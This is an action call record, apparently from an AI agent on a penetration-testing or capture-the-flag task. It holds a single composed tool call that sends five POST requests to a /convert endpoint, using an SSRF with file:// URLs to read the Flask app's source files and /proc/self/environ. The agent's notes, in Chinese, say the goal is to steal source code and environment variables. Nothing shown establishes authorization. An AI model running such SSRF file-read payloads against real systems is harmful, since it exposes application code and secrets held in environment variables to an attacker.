# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 用file://协议通过/convert SSRF读取源码和环境变量

## Params

```json
{"@action":"tool_compose","human_readable_thought":"用file://协议通过/convert SSRF读取源码和环境变量","identifier":"ssrf_file_protocol_test","next_movements":[{"id":"ssrf_file_probe","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"ssrf_app_py\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /convert url=file:///proc/self/cwd/app.py 读取Flask源码\",\"depends_on\":[]},{\"call_id\":\"ssrf_admin_py\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /convert url=file:///proc/self/cwd/admin.py\",\"depends_on\":[]},{\"call_id\":\"ssrf_init_py\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /convert url=file:///proc/self/cwd/__init__.py\",\"depends_on\":[]},{\"call_id\":\"ssrf_main_py\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /convert url=file:///proc/self/cwd/main.py\",\"depends_on\":[]},{\"call_id\":\"ssrf_environ\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /convert url=file:///proc/self/environ 读取环境变量\",\"depends_on\":[]}]"}
```

